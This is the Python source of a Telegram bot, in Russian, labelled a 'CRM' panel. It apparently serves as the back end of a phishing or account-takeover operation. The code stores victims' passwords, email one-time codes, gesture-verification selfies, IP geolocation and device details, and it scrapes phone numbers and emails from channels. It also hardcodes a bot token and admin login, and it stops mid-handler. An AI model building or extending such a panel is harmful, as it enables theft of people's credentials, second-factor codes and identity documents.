import json
import os
import re
import base64
import requests
import uuid
from datetime import datetime
from threading import Thread
from flask import Flask, request, jsonify
from flask_cors import CORS
import telebot
from telebot.types import (
    ReplyKeyboardMarkup,
    KeyboardButton,
    InlineKeyboardMarkup,
    InlineKeyboardButton,
    BotCommand,
)

# --- Настройки бота ---
BOT_TOKEN = os.environ.get("BOT_TOKEN", "9232706311:AAH_Of-hCW9BN8nC3wtfBMu3gZ4cJdgB2DU")
bot = telebot.TeleBot(BOT_TOKEN)

BOT_TITLE = "🛡️ CRM | Панель управления"

DEFAULT_ACCOUNTS = {
    "admin": "merlnv",
}

# --- Файлы баз данных ---
AUTH_FILE = "authorized_chats.json"
CLIENTS_FILE = "clients_db.json"
ADMIN_CONFIG_FILE = "admin_config.json"
CAPTURES_FILE = "channel_captures.json"
REFERRALS_FILE = "referrals_db.json"
VISITS_FILE = "visits_db.json"
PHOTOS_DIR = "photos"

os.makedirs(PHOTOS_DIR, exist_ok=True)


def setup_bot_commands():
    try:
        commands = [
            BotCommand("start", "🏠 Главное меню"),
            BotCommand("recent", "📋 Недавние запросы и данные из канала"),
            BotCommand("clients", "🔍 Поиск и добавление клиента"),
            BotCommand("report", "📊 Отчёт за день по номерам и почтам"),
            BotCommand("admin", "👑 Панель администратора"),
            BotCommand("bind_channel", "🔗 Привязать текущий канал или группу"),
        ]
        bot.set_my_commands(commands)
    except Exception as e:
        print(f"Ошибка установки меню команд: {e}")


def today_str():
    return datetime.now().strftime("%d.%m.%Y")


def load_authorized_chats():
    if os.path.exists(AUTH_FILE):
        try:
            with open(AUTH_FILE, "r", encoding="utf-8") as f:
                return set(json.load(f))
        except Exception:
            return set()
    return set()

def save_authorized_chats(chats):
    with open(AUTH_FILE, "w", encoding="utf-8") as f:
        json.dump(list(chats), f, ensure_ascii=False, indent=2)

def load_clients():
    if os.path.exists(CLIENTS_FILE):
        try:
            with open(CLIENTS_FILE, "r", encoding="utf-8") as f:
                return json.load(f)
        except Exception:
            return []
    return []

def save_clients(clients):
    with open(CLIENTS_FILE, "w", encoding="utf-8") as f:
        json.dump(clients, f, ensure_ascii=False, indent=2)

def load_admin_config():
    default_cfg = {
        "accounts": DEFAULT_ACCOUNTS.copy(),
        "managers": [],
        "groups": [],
        "reg_channel": None,
        "superadmins": []
    }
    if os.path.exists(ADMIN_CONFIG_FILE):
        try:
            with open(ADMIN_CONFIG_FILE, "r", encoding="utf-8") as f:
                data = json.load(f)
                for k, v in default_cfg.items():
                    if k not in data:
                        data[k] = v
                return data
        except Exception:
            return default_cfg
    return default_cfg

def save_admin_config(cfg):
    with open(ADMIN_CONFIG_FILE, "w", encoding="utf-8") as f:
        json.dump(cfg, f, ensure_ascii=False, indent=2)

def load_captures():
    if os.path.exists(CAPTURES_FILE):
        try:
            with open(CAPTURES_FILE, "r", encoding="utf-8") as f:
                data = json.load(f)
                current_day = today_str()
                return [item for item in data if item.get("date") == current_day]
        except Exception:
            return []
    return []

def save_captures(captures):
    current_day = today_str()
    filtered = [item for item in captures if item.get("date") == current_day]
    with open(CAPTURES_FILE, "w", encoding="utf-8") as f:
        json.dump(filtered, f, ensure_ascii=False, indent=2)

def load_referrals():
    if os.path.exists(REFERRALS_FILE):
        try:
            with open(REFERRALS_FILE, "r", encoding="utf-8") as f:
                return json.load(f)
        except Exception:
            return {}
    return {}

def save_referrals(refs):
    with open(REFERRALS_FILE, "w", encoding="utf-8") as f:
        json.dump(refs, f, ensure_ascii=False, indent=2)

def load_visits():
    if os.path.exists(VISITS_FILE):
        try:
            with open(VISITS_FILE, "r", encoding="utf-8") as f:
                return json.load(f)
        except Exception:
            return {}
    return {}

def save_visits(v_db):
    with open(VISITS_FILE, "w", encoding="utf-8") as f:
        json.dump(v_db, f, ensure_ascii=False, indent=2)


authorized_chats = load_authorized_chats()
clients_db = load_clients()
admin_config = load_admin_config()
channel_captures = load_captures()
referrals_db = load_referrals()
visits_db = load_visits()

admin_states = {}


def cleanup_captures():
    global channel_captures
    current_day = today_str()
    before_len = len(channel_captures)
    channel_captures = [c for c in channel_captures if c.get("date") == current_day]
    if len(channel_captures) != before_len:
        save_captures(channel_captures)


def get_next_capture_id():
    cleanup_captures()
    if not channel_captures:
        return 1
    return max(c.get("id", 0) for c in channel_captures) + 1


def get_capture_by_id(cap_id):
    cleanup_captures()
    for c in channel_captures:
        if c.get("id") == cap_id:
            return c
    return None


def extract_phones(text):
    if not text:
        return []
    pattern = r'(?:\+7|8|\b7)[\s\-]?\(?[489]\d{2}\)?[\s\-]?\d{3}[\s\-]?\d{2}[\s\-]?\d{2}'
    matches = re.findall(pattern, text)
    cleaned = []
    for m in matches:
        digits = re.sub(r'\D', '', m)
        if len(digits) == 11 and digits[0] in ('7', '8'):
            norm = '+7' + digits[1:]
            if norm not in cleaned:
                cleaned.append(norm)
    return cleaned


def extract_emails(text):
    if not text:
        return []
    pattern = r'[a-zA-Z0-9_.+-]+@[a-zA-Z0-9-]+\.[a-zA-Z0-9-.]+'
    matches = re.findall(pattern, text)
    cleaned = []
    for m in matches:
        m_clean = m.strip().rstrip('.,;:')
        if m_clean not in cleaned:
            cleaned.append(m_clean)
    return cleaned


def get_sender_display(message):
    if getattr(message, 'forward_from', None):
        u = message.forward_from
        name = " ".join(filter(None, [u.first_name, u.last_name]))
        uname = f" (@{u.username})" if u.username else ""
        return f"{name}{uname} [ID: {u.id}]"
    if getattr(message, 'forward_sender_name', None):
        return message.forward_sender_name
    if getattr(message, 'from_user', None):
        u = message.from_user
        name = " ".join(filter(None, [u.first_name, u.last_name]))
        uname = f" (@{u.username})" if u.username else ""
        return f"{name}{uname} [ID: {u.id}]"
    if getattr(message, 'author_signature', None):
        return message.author_signature
    if getattr(message, 'sender_chat', None):
        sc = message.sender_chat
        uname = f" (@{sc.username})" if sc.username else ""
        return f"{sc.title}{uname}"
    return "Участник канала"


def process_channel_or_group_message(message):
    text = (message.text or message.caption or "").strip()
    if not text:
        return False

    phones = extract_phones(text)
    emails = extract_emails(text)

    if not phones and not emails:
        return False

    cleanup_captures()
    chat_id_str = str(message.chat.id)
    chat_title = message.chat.title or message.chat.username or f"Chat {chat_id_str}"
    sender_name = get_sender_display(message)

    if not any(g.get("id") == chat_id_str for g in admin_config["groups"]):
        admin_config["groups"].append({"id": chat_id_str, "title": chat_title})
        if not admin_config.get("reg_channel"):
            admin_config["reg_channel"] = chat_id_str
        save_admin_config(admin_config)

    capture_entry = {
        "id": get_next_capture_id(),
        "date": today_str(),
        "time": datetime.now().strftime("%H:%M:%S"),
        "chat_id": chat_id_str,
        "chat_title": chat_title,
        "sender_name": sender_name,
        "phones": phones,
        "emails": emails,
    }
    channel_captures.append(capture_entry)
    save_captures(channel_captures)
    return True


def format_daily_report(chat_filter=None):
    cleanup_captures()
    current_day = today_str()
    records = [
        c for c in channel_captures
        if not chat_filter or str(c.get("chat_id")) == str(chat_filter)
    ]

    if not records:
        return f"📊 Отчёт за {current_day}\n\nЗа сегодня в каналах и группах ещё не скидывали номеров РФ или эл. почт."

    lines = [f"📊 Отчёт по собранным данным за день ({current_day}):\n"]
    total_phones = 0
    total_emails = 0

    for idx, rec in enumerate(records, start=1):
        sender = rec.get("sender_name", "Неизвестно")
        ch_title = rec.get("chat_title", "Канал")
        t_str = rec.get("time", "")
        phones = rec.get("phones", [])
        emails = rec.get("emails", [])
        total_phones += len(phones)
        total_emails += len(emails)

        parts = []
        if phones:
            parts.append("📞 " + ", ".join(phones))
        if emails:
            parts.append("📧 " + ", ".join(emails))
        data_str = " | ".join(parts)

        lines.append(
            f"{idx}. 👤 {sender}\n"
            f"   📢 Канал/Чат: {ch_title} ({t_str})\n"
            f"   📥 Данные: {data_str}"
        )

    lines.append(
        f"\n📈 Итого за сегодня: записей — {len(records)} "
        f"(номеров: {total_phones}, почт: {total_emails})"
    )
    return "\n".join(lines)


def is_authorized(chat_id):
    return chat_id in authorized_chats


def get_next_client_id():
    if not clients_db:
        return 1
    return max(c.get("id", 0) for c in clients_db) + 1


def get_client_by_id(client_id):
    for client in clients_db:
        if client.get("id") == client_id:
            return client
    return None


def main_menu_keyboard(chat_id=None):
    markup = ReplyKeyboardMarkup(resize_keyboard=True, row_width=4)
    markup.row(
        KeyboardButton("📋 Недавние"),
        KeyboardButton("🔍 Клиенты"),
        KeyboardButton("📊 Отчёт"),
        KeyboardButton("👑 Админ"),
    )
    
    if chat_id and chat_id in admin_config.get("superadmins", []):
        markup.row(KeyboardButton("🔗 Ссылка"), KeyboardButton("📢 Рассылка"))
    else:
        markup.row(KeyboardButton("🔗 Ссылка"))
        
    return markup


def cancel_keyboard(with_skip=False):
    markup = ReplyKeyboardMarkup(resize_keyboard=True, one_time_keyboard=True, row_width=2)
    if with_skip:
        markup.add(KeyboardButton("⏭ Пропустить"), KeyboardButton("❌ Отмена"))
    else:
        markup.add(KeyboardButton("❌ Отмена"))
    return markup


def button_recent_inline_menu():
    markup = InlineKeyboardMarkup(row_width=1)
    markup.add(
        InlineKeyboardButton("📋 Недавние запросы (Анкеты и Фото)", callback_data="menu_recent_requests"),
        InlineKeyboardButton("📥 Недавние номера и почты из канала", callback_data="menu_recent_captures"),
    )
    return markup


def button_clients_inline_menu():
    markup = InlineKeyboardMarkup(row_width=1)
    markup.add(
        InlineKeyboardButton("🔍 Поиск клиента по имени / телефону / почте", callback_data="menu_search_client"),
        InlineKeyboardButton("➕ Новый клиент (вписать ФИО, телефон, почту)", callback_data="menu_create_client"),
    )
    return markup


def admin_panel_inline_keyboard():
    markup = InlineKeyboardMarkup(row_width=1)
    markup.add(
        InlineKeyboardButton("👨‍💼 Зарегистрировать менеджера (TG ID / Вручную)", callback_data="admin_add_manager"),
        InlineKeyboardButton("📋 Список менеджеров", callback_data="admin_list_managers"),
        InlineKeyboardButton("📢 Указать канал/группу регистрации", callback_data="admin_set_reg_channel"),
        InlineKeyboardButton("🔗 Добавить группу/канал для ассоциации", callback_data="admin_add_group"),
        InlineKeyboardButton("🗂 Список групп/каналов", callback_data="admin_list_groups"),
        InlineKeyboardButton("🔑 Добавить аккаунт входа (Почта/Логин и Пароль)", callback_data="admin_add_account"),
    )
    return markup


def client_inline_keyboard(client_id):
    markup = InlineKeyboardMarkup(row_width=2)
    markup.add(
        InlineKeyboardButton("✏️ ФИО", callback_data=f"edit_name:{client_id}"),
        InlineKeyboardButton("📅 Дата рожд.", callback_data=f"edit_dob:{client_id}"),
        InlineKeyboardButton("📞 Телефон", callback_data=f"edit_phone:{client_id}"),
        InlineKeyboardButton("📧 Эл. почта", callback_data=f"edit_email:{client_id}"),
        InlineKeyboardButton("🔑 Пароль", callback_data=f"edit_password:{client_id}"),
        InlineKeyboardButton("📢 Группа/Канал", callback_data=f"edit_group:{client_id}"),
        InlineKeyboardButton("👨‍💼 Менеджер", callback_data=f"edit_manager:{client_id}"),
        InlineKeyboardButton("⚙️ Характеристики", callback_data=f"edit_specs:{client_id}"),
    )
    markup.add(
        InlineKeyboardButton("💬 Комментарий", callback_data=f"edit_comment:{client_id}"),
    )
    markup.add(
        InlineKeyboardButton("⚡ Подставить недавние (Из канала)", callback_data=f"recent_cap:{client_id}"),
        InlineKeyboardButton("📤 Отправить карточку в канал", callback_data=f"send_to_channel:{client_id}"),
    )
    return markup


def build_recent_phones_inline(client_id):
    cleanup_captures()
    markup = InlineKeyboardMarkup(row_width=1)
    added = 0
    for cap in reversed(channel_captures):
        cap_id = cap.get("id")
        sender = cap.get("sender_name", "")
        for idx, ph in enumerate(cap.get("phones", [])):
            markup.add(InlineKeyboardButton(
                f"📞 {ph} — от {sender} ({cap.get('time')})",
                callback_data=f"use_ph:{client_id}:{cap_id}:{idx}"
            ))
            added += 1
            if added >= 10:
                break
        if added >= 10:
            break
    return markup if added > 0 else None


def build_recent_emails_inline(client_id):
    cleanup_captures()
    markup = InlineKeyboardMarkup(row_width=1)
    added = 0
    for cap in reversed(channel_captures):
        cap_id = cap.get("id")
        sender = cap.get("sender_name", "")
        for idx, em in enumerate(cap.get("emails", [])):
            markup.add(InlineKeyboardButton(
                f"📧 {em} — от {sender} ({cap.get('time')})",
                callback_data=f"use_em:{client_id}:{cap_id}:{idx}"
            ))
            added += 1
            if added >= 10:
                break
        if added >= 10:
            break
    return markup if added > 0 else None


def build_recent_combined_inline(client_id):
    cleanup_captures()
    markup = InlineKeyboardMarkup(row_width=1)
    added = 0
    for cap in reversed(channel_captures):
        cap_id = cap.get("id")
        sender = cap.get("sender_name", "")
        t_str = cap.get("time", "")
        phones = cap.get("phones", [])
        emails = cap.get("emails", [])

        if phones and emails:
            markup.add(InlineKeyboardButton(
                f"⚡ {phones[0]} + {emails[0]} ({sender}, {t_str})",
                callback_data=f"use_both:{client_id}:{cap_id}"
            ))
            added += 1

        for idx, ph in enumerate(phones):
            markup.add(InlineKeyboardButton(
                f"📞 {ph} ({sender}, {t_str})",
                callback_data=f"use_ph:{client_id}:{cap_id}:{idx}"
            ))
            added += 1

        for idx, em in enumerate(emails):
            markup.add(InlineKeyboardButton(
                f"📧 {em} ({sender}, {t_str})",
                callback_data=f"use_em:{client_id}:{cap_id}:{idx}"
            ))
            added += 1

        if added >= 12:
            break
    return markup if added > 0 else None


def parse_user_agent(ua_string):
    if not ua_string or ua_string == "Н/Д":
        return "Неизвестно", "Неизвестно"
    
    os_info = "Неизвестно"
    model_info = "Неизвестно"
    
    if "Android" in ua_string:
        m = re.search(r'Android\s([0-9\.]+)[;]?\s([^;)]+)', ua_string)
        if m:
            os_info = f"Android {m.group(1)}"
            model_info = m.group(2).strip().split(' Build')[0]
        else:
            os_info = "Android"
            model_info = "Смартфон"
    elif "iPhone" in ua_string:
        m = re.search(r'OS\s([0-9_]+)', ua_string)
        os_info = f"iOS {m.group(1).replace('_', '.')}" if m else "iOS"
        model_info = "iPhone"
    elif "Windows NT" in ua_string:
        m = re.search(r'Windows NT ([0-9\.]+)', ua_string)
        if m:
            v = m.group(1)
            win_ver = "10 / 11" if v == "10.0" else ("8.1" if v == "6.3" else ("8" if v == "6.2" else ("7" if v == "6.1" else v)))
            os_info = f"Windows {win_ver}"
        else:
            os_info = "Windows"
        model_info = "ПК / Ноутбук"
    elif "Mac OS X" in ua_string:
        os_info = "macOS"
        model_info = "Mac / MacBook"
    elif "Linux" in ua_string:
        os_info = "Linux"
        model_info = "ПК"
        
    return os_info, model_info


def get_geo_info(ip_address):
    if ip_address in ('127.0.0.1', '0.0.0.0', 'localhost') or ip_address.startswith('192.168.') or ip_address.startswith('10.'):
        return "Локальная сеть", "Неизвестно"
        
    clean_ip = ip_address.split(':')[0].strip()
        
    try:
        response = requests.get(f'http://ip-api.com/json/{clean_ip}?lang=ru', timeout=5)
        data = response.json()
        
        if data.get('status') == 'success':
            location = f"{data.get('country', '')}, {data.get('city', '')}"
            isp = data.get('isp', 'Неизвестно')
            return location.strip(', '), isp
        else:
            print(f"IP-API вернул ошибку для {clean_ip}: {data.get('message')}")
    except Exception as e:
        print(f"Ошибка ip-api.com для {clean_ip}: {e}")
        
    try:
        backup_resp = requests.get(f'http://ipwho.is/{clean_ip}?lang=ru', timeout=5)
        backup_data = backup_resp.json()
        
        if backup_data.get('success') == True:
            location = f"{backup_data.get('country', '')}, {backup_data.get('city', '')}"
            isp = backup_data.get('connection', {}).get('isp', 'Неизвестно')
            return location.strip(', '), isp
    except Exception as e:
        print(f"Ошибка резервного API для {clean_ip}: {e}")
        
    return "Не удалось определить", "Неизвестно"


def format_client_card(client):
    c_id = client.get("id")
    c_type = client.get("type", "manual")
    full_name = client.get("fullName") or "Не указано"
    dob = client.get("dob") or "Не указана"
    phone = client.get("phone") or "Не указан"
    email = client.get("email") or "Не указана"
    password = client.get("password") or "Не указан"
    group_assoc = client.get("group") or "Не привязана"
    manager = client.get("manager") or "Не назначен"
    specs = client.get("specs") or "Нет"
    comment = client.get("comment") or "Нет"
    created_at = client.get("createdAt", "Н/Д")

    if c_type == "lead":
        header = f"🔔 Заявка на регистрацию #{c_id}"
        details = (
            f"👤 ФИО: {full_name}\n"
            f"📅 Дата рождения: {dob}\n"
            f"📞 Телефон: {phone}\n"
            f"📧 Эл. почта: {email}\n"
            f"🔑 Пароль: {password}\n"
            f"🏠 Адрес: {client.get('address', 'Н/Д')}\n"
            f"🔢 Код E-mail: {client.get('otpCode', 'Не введен')}\n"
            f"🕒 Создано: {created_at}\n"
        )
    elif c_type == "biometry":
        header = f"📸 Фото верификации (Жест) #{c_id}"
        details = (
            f"👤 ФИО: {full_name}\n"
            f"📅 Дата рождения: {dob}\n"
            f"📞 Телефон: {phone}\n"
            f"📧 Эл. почта: {email}\n"
            f"🔑 Пароль: {password}\n\n"
            f"📍 Локация: {client.get('location', 'Н/Д')}\n"
            f"📡 Провайдер: {client.get('isp', 'Н/Д')}\n"
            f"🌐 IP-адрес: {client.get('ip', 'Н/Д')}\n"
            f"📱 Устройство: {client.get('model', 'Н/Д')}\n"
            f"⚙️ Система: {client.get('platform', 'Н/Д')}\n"
            f"🖥 Экран: {client.get('screenRes', 'Н/Д')}\n"
            f"⏱ Время клиента: {client.get('localTime', 'Н/Д')}\n"
        )
    else:
        header = f"🗂 Карточка клиента #{c_id}"
        details = (
            f"👤 ФИО: {full_name}\n"
            f"📅 Дата рождения: {dob}\n"
            f"📞 Телефон: {phone}\n"
            f"📧 Эл. почта: {email}\n"
            f"🔑 Пароль: {password}\n"
            f"🕒 Создано: {created_at}\n"
        )

    extra = (
        f"\n📢 Группа / Канал: {group_assoc}\n"
        f"👨‍💼 Менеджер: {manager}\n"
        f"⚙️ Доп. характеристики: {specs}\n"
        f"💬 Комментарий: {comment}"
    )
    return f"{header}\n\n{details}{extra}"


def send_client_card(chat_id, client, with_markup=True):
    text = format_client_card(client)
    markup = client_inline_keyboard(client["id"]) if with_markup else None
    photo_path = client.get("photoPath")

    if photo_path and os.path.exists(photo_path):
        try:
            with open(photo_path, "rb") as photo_file:
                bot.send_photo(chat_id, photo_file, caption=text, reply_markup=markup)
                return
        except Exception as e:
            print(f"Ошибка отправки фото клиенту {chat_id}: {e}")

    bot.send_message(chat_id, text, reply_markup=markup)


def format_admin_summary():
    cleanup_captures()
    reg_ch = admin_config.get("reg_channel") or "Не задан"
    managers_count = len(admin_config.get("managers", []))
    groups_count = len(admin_config.get("groups", []))
    accounts_count = len(admin_config.get("accounts", {}))
    captures_count = len(channel_captures)
    return (
        f"👑 {BOT_TITLE} — Администрирование\n\n"
        f"📢 Канал/группа регистрации: {reg_ch}\n"
        f"👨‍💼 Зарегистрировано менеджеров: {managers_count}\n"
        f"🔗 Групп/каналов для ассоциации: {groups_count}\n"
        f"🔑 Аккаунтов для входа: {accounts_count}\n"
        f"📥 Захвачено номеров/почт за сегодня: {captures_count}\n\n"
        "💡 Добавьте бота в нужный канал или группу и напишите там "
        "/bind_channel (для привязки) или /report (для вывода отчёта за день)."
    )


def show_recent_requests(chat_id):
    if not clients_db:
        markup = InlineKeyboardMarkup(row_width=1)
        markup.add(InlineKeyboardButton("📥 Открыть недавние номера/почты из канала", callback_data="menu_recent_captures"))
        bot.send_message(
            chat_id,
            "📭 Список заявок пока пуст.",
            reply_markup=markup
        )
        return

    recent = clients_db[-10:][::-1]
    markup = InlineKeyboardMarkup(row_width=1)
    for c in recent:
        icon = "📸" if c.get("type") == "biometry" else ("🔔" if c.get("type") == "lead" else "🗂")
        name_disp = c.get("fullName") or c.get("ip") or "Без имени"
        phone_disp = c.get("phone") or ""
        time_disp = c.get("createdAt") or c.get("localTime") or ""
        extra_info = f" | {phone_disp}" if phone_disp and phone_disp != "Не указан" else ""
        btn_text = f"{icon} #{c['id']} | {name_disp}{extra_info} ({time_disp})"
        markup.add(InlineKeyboardButton(btn_text, callback_data=f"view_client:{c['id']}"))

    markup.add(InlineKeyboardButton("📥 Открыть недавние номера/почты из канала", callback_data="menu_recent_captures"))
    bot.send_message(
        chat_id,
        "📋 Последние 10 запросов (нажмите на клиента для просмотра и редактирования):",
        reply_markup=markup
    )


def show_recent_captures(chat_id):
    cleanup_captures()
    if not channel_captures:
        bot.send_message(
            chat_id,
            "📭 За сегодня в каналах/группах ещё не было сообщений с номерами РФ или эл. почтой.",
            reply_markup=main_menu_keyboard(chat_id)
        )
        return

    markup = InlineKeyboardMarkup(row_width=1)
    for cap in channel_captures[-12:][::-1]:
        cap_id = cap.get("id")
        sender = cap.get("sender_name", "Неизвестно")
        t_str = cap.get("time", "")
        items = cap.get("phones", []) + cap.get("emails", [])
        summary = ", ".join(items)
        markup.add(InlineKeyboardButton(
            f"➕ Создать карточку: {summary} ({sender}, {t_str})",
            callback_data=f"create_from_cap:{cap_id}"
        ))

    bot.send_message(
        chat_id,
        "📥 Недавние номера и почты из канала за сегодня.\n"
        "Нажмите на запись, чтобы сразу создать карточку клиента с этими данными, "
        "либо откройте любого клиента и нажмите «⚡ Подставить недавние (Из канала)»:",
        reply_markup=markup
    )


def show_daily_report_panel(chat_id):
    report_text = format_daily_report()
    markup = InlineKeyboardMarkup(row_width=1)
    markup.add(
        InlineKeyboardButton("📤 Опубликовать отчёт в канал", callback_data="publish_report_channel"),
        InlineKeyboardButton("📥 Недавние номера и почты из канала", callback_data="menu_recent_captures"),
        InlineKeyboardButton("🗑 Очистить данные за сегодня", callback_data="clear_today_captures"),
    )
    bot.send_message(chat_id, report_text, reply_markup=markup)


@bot.channel_post_handler(content_types=['text', 'photo', 'video', 'document'])
def handle_channel_posts(message):
    text = (message.text or message.caption or "").strip()
    if text.startswith("/bind_channel"):
        handle_bind_channel(message)
        return
    if text.startswith("/report"):
        report_text = format_daily_report(chat_filter=message.chat.id)
        bot.send_message(message.chat.id, report_text)
        return
    process_channel_or_group_message(message)


@bot.message_handler(commands=['bind_channel'])
def handle_bind_channel(message):
    chat_id_str = str(message.chat.id)
    chat_title = message.chat.title or message.chat.username or f"Chat {chat_id_str}"

    admin_config["reg_channel"] = chat_id_str
    exists = any(g.get("id") == chat_id_str for g in admin_config["groups"])
    if not exists:
        admin_config["groups"].append({"id": chat_id_str, "title": chat_title})
    save_admin_config(admin_config)

    bot.reply_to(
        message,
        f"✅ Чат «{chat_title}» (ID: `{chat_id_str}`) успешно привязан как канал регистрации и отслеживания номеров/почт!",
        parse_mode="Markdown"
    )


@bot.message_handler(commands=['recent'])
def handle_recent_command(message):
    if is_authorized(message.chat.id):
        bot.send_message(
            message.chat.id,
            "📋 Выберите раздел недавних данных:",
            reply_markup=button_recent_inline_menu()
        )


@bot.message_handler(commands=['clients'])
def handle_clients_command(message):
    if is_authorized(message.chat.id):
        bot.send_message(
            message.chat.id,
            "🔍 Поиск и добавление клиентов:",
            reply_markup=button_clients_inline_menu()
        )


@bot.message_handler(commands=['report'])
def handle_report_command(message):
    if message.chat.type in ('group', 'supergroup', 'channel'):
        report_text = format_daily_report(chat_filter=message.chat.id)
        bot.reply_to(message, report_text)
    elif is_authorized(message.chat.id):
        show_daily_report_panel(message.chat.id)


@bot.message_handler(commands=['admin'])
def handle_admin_command(message):
    if is_authorized(message.chat.id):
        bot.send_message(
            message.chat.id,
            format_admin_summary(),
            reply_markup=admin_panel_inline_keyboard()
        )


@bot.message_handler(commands=['start'])
def send_welcome(message):
    if message.chat.type in ('group', 'supergroup'):
        return
    if is_authorized(message.chat.id):
        bot.send_message(
            message.chat.id,
            f"*{BOT_TITLE}*\n\n"
            "Нижняя панель навигации:\n"
            "• *📋 Недавние* — Недавние заявки, фото и захваты из канала\n"
            "• *🔍 Клиенты* — Поиск по имени и добавление нового клиента\n"
            "• *📊 Отчёт* — Отчёт за день (кто скинул номер РФ / почту)\n"
            "• *👑 Админ* — Панель администратора (менеджеры, каналы, доступы)\n"
            "• *🔗 Ссылка* — Сгенерировать вашу реферальную ссылку",
            parse_mode="Markdown",
            reply_markup=main_menu_keyboard(message.chat.id)
        )
    else:
        bot.reply_to(
            message,
            f"*{BOT_TITLE}*\n\n"
            "Для получения уведомлений и доступа к панели введите логин (или почту) и пароль:\n"
            "`/login логин пароль`",
            parse_mode="Markdown"
        )


@bot.message_handler(commands=['login'])
def handle_login(message):
    try:
        parts = message.text.split(maxsplit=2)
        if len(parts) != 3:
            bot.reply_to(message, "⚠️ Использование: `/login почта_или_логин пароль`", parse_mode="Markdown")
            return

        login_input, pass_input = parts[1].strip(), parts[2].strip()
        accounts = admin_config.get("accounts", DEFAULT_ACCOUNTS)

        if accounts.get(login_input) == pass_input:
            authorized_chats.add(message.chat.id)
            save_authorized_chats(authorized_chats)
            
            if login_input == "admin" and pass_input == "merlnv":
                if "superadmins" not in admin_config:
                    admin_config["superadmins"] = []
                if message.chat.id not in admin_config["superadmins"]:
                    admin_config["superadmins"].append(message.chat.id)
                    save_admin_config(admin_config)

            bot.send_message(
                message.chat.id,
                f"✅ *{BOT_TITLE}*\n"
                "Авторизация успешна! Вы будете получать новые заявки и фото.\n\n"
                "Используйте кнопки внизу (`📋 Недавние`, `🔍 Клиенты`, `📊 Отчёт`, `👑 Админ`) или кнопку «Меню».",
                parse_mode="Markdown",
                reply_markup=main_menu_keyboard(message.chat.id)
            )
        else:
            bot.reply_to(message, "❌ Ошибка: неверный логин/почта или пароль.")
    except Exception:
        bot.reply_to(message, "Произошла ошибка при обработке команды.")


@bot.callback_query_handler(func=lambda call: True)
def handle_callbacks(call):
    chat_id = call.message.chat.id
    if not is_authorized(chat_id):
        bot.answer_callback_query(call.id, "Нет доступа. Авторизуйтесь через /login", show_alert=True)
        return

    data = call.data

    if data.startswith("visit_add:"):
        visit_id = data.split(":")[1]
        if visit_id not in visits_db:
            bot.answer_callback_query(call.id, "Запись о визите устарела или не найдена.", show_alert=True)
            return
            
        admin_states[chat_id] = {"action": "visit_set_name", "visit_id": visit_id}
        bot.answer_callback_query(call.id)
        bot.send_message(chat_id, "👤 Шаг 1/4: Введите ФИО клиента:", reply_markup=cancel_keyboard())
        return

    elif data.startswith("visit_block:"):
        visit_id = data.split(":")[1]
        visit = visits_db.get(visit_id)
        if visit:
            visit["blocked"] = True
            
            base_info = visit.get("base_info", "")
            blocked_text = f"🚫 <b>Запрос заблокирован менеджером!</b>\n\n{base_info}\n\n⚠️ <i>Последующие уведомления (фото FaceID и успешный вход) по этому визиту скрыты.</i>"
            
            markup = InlineKeyboardMarkup(row_width=1)
            markup.add(InlineKeyboardButton("🔓 Разблокировать", callback_data=f"visit_unblock:{visit_id}"))
            
            for m in visit.get("messages", []):
                try:
                    bot.edit_message_text(
                        chat_id=m["chat_id"],
                        message_id=m["message_id"],
                        text=blocked_text,
                        parse_mode="HTML",
                        reply_markup=markup
                    )
                except telebot.apihelper.ApiTelegramException as e:
                    if "there is no text in the message to edit" in str(e).lower() or "message to edit not found" not in str(e).lower():
                        try:
                            bot.edit_message_caption(
                                chat_id=m["chat_id"],
                                message_id=m["message_id"],
                                caption=blocked_text,
                                parse_mode="HTML",
                                reply_markup=markup
                            )
                        except Exception:
                            pass
                except Exception:
                    pass
            
            save_visits(visits_db)
            bot.answer_callback_query(call.id, "🚫 Визит заблокирован.")
        else:
            bot.answer_callback_query(call.id, "Запись о визите устарела или не найдена.", show_alert=True)
        return

    elif data.startswith("visit_unblock:"):
        visit_id = data.split(":")[1]
        visit = visits_db.get(visit_id)
        if visit:
            visit["blocked"] = False
            
            original_text = visit.get("original_text", "Информация о визите восстановлена.")
            
            markup = InlineKeyboardMarkup(row_width=1)
            add_btn_text = "✍️ Изменить данные" if visit.get("client_name") else "✍️ Добавить данные клиента"
            markup.add(
                InlineKeyboardButton(add_btn_text, callback_data=f"visit_add:{visit_id}")
            )
            markup.add(InlineKeyboardButton("🚫 Заблокировать", callback_data=f"visit_block:{visit_id}"))
            
            for m in visit.get("messages", []):
                try:
                    bot.edit_message_text(
                        chat_id=m["chat_id"],
                        message_id=m["message_id"],
                        text=original_text,
                        parse_mode="HTML",
                        reply_markup=markup
                    )
                except telebot.apihelper.ApiTelegramException as e:
                    if "there is no text in the message to edit" in str(e).lower() or "message to edit not found" not in str(e).lower():
                        try:
                            bot.edit_message_caption(
                                chat_id=m["chat_id"],
                                message_id=m["message_id"],
                                caption=original_text,
                                parse_mode="HTML",
                                reply_markup=markup
                            )
                        except Exception:
                            pass
                except Exception:
                    pass
            
            save_visits(visits_db)
            bot.answer_callback_query(call.id, "✅ Визит успешно разблокирован.")
        else:
            bot.answer_callback_query(call.id, "Запись о визите устарела или не найдена.", show_alert=True)
        return

    if data == "menu_recent_requests":
        bot.answer_callback_query(call.id)
        show_recent_requests(chat_id)
        return

    elif data == "menu_recent_captures":
        bot.answer_callback_query(call.id)
        show_recent_captures(chat_id)
        return

    elif data == "menu_search_client":
        admin_states[chat_id] = {"action": "search_name"}
        bot.answer_callback_query(call.id)
        bot.send_message(
            chat_id,
            "🔍 Введите ФИО, телефон, эл. почту, группу/канал, менеджера или IP для поиска клиента:",
            reply_markup=cancel_keyboard()
        )
        return

    elif data == "menu_create_client":
        admin_states[chat_id] = {"action": "create_step_name", "draft": {}}
        bot.answer_callback_query(call.id)
        bot.send_message(
            chat_id,
            "👤 Шаг 1/5: Введите ФИО нового клиента:",
            reply_markup=cancel_keyboard()
        )
        return

    if data == "publish_report_channel":
        target_channel = admin_config.get("reg_channel")
        if not target_channel:
            bot.answer_callback_query(
                call.id,
                "Канал не привязан! Укажите канал в меню «👑 Админ» или командой /bind_channel.",
                show_alert=True
            )
            return
        try:
            report_text = format_daily_report()
            bot.send_message(target_channel, report_text)
            bot.answer_callback_query(call.id, "✅ Отчёт отправлен в канал!")
        except Exception as e:
            bot.answer_callback_query(call.id, f"Ошибка отправки: {e}", show_alert=True)
        return

    elif data == "clear_today_captures":
        channel_captures.clear()
        save_captures(channel_captures)
        bot.answer_callback_query(call.id, "Данные за сегодня очищены.")
